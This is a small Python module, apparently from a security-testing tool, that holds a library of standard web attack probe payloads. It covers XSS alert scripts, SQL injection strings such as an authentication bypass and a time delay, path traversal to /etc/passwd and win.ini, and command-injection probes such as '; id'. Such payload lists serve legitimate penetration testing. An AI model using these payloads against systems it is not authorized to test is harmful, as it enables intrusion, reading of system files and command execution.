PAYLOAD_LIBRARY = {
    "XSS": [
        {"name": "Basic Alert", "payload": "<script>alert(1)</script>", "desc": "Standard alert box test."},
        {"name": "Img Error", "payload": "<img src=x onerror=alert(1)>", "desc": "Common bypass for basic filters."},
        {"name": "Svg Load", "payload": "<svg onload=alert(1)>", "desc": "SVG based payload."}
    ],
    "SQLi": [
        {"name": "Auth Bypass", "payload": "' OR '1'='1", "desc": "Basic authentication bypass."},
        {"name": "Union Select", "payload": "' UNION SELECT NULL,NULL,NULL--", "desc": "Testing for UNION based SQLi."},
        {"name": "Sleep/Time", "payload": "'; WAITFOR DELAY '0:0:5'--", "desc": "Time-based blind SQLi check (MSSQL)."}
    ],
    "LFI": [
        {"name": "Passwd", "payload": "../../../etc/passwd", "desc": "Classic Linux file inclusion check."},
        {"name": "Win.ini", "payload": "../../../windows/win.ini", "desc": "Classic Windows file inclusion check."}
    ],
    "RCE": [
        {"name": "Id", "payload": "; id", "desc": "Basic command execution check (Linux)."},
        {"name": "Whoami", "payload": "& whoami", "desc": "Basic command execution check (Windows)."}
    ]
}

def get_payloads(category: str = None):
    if category:
        return PAYLOAD_LIBRARY.get(category.upper(), [])
    return PAYLOAD_LIBRARY
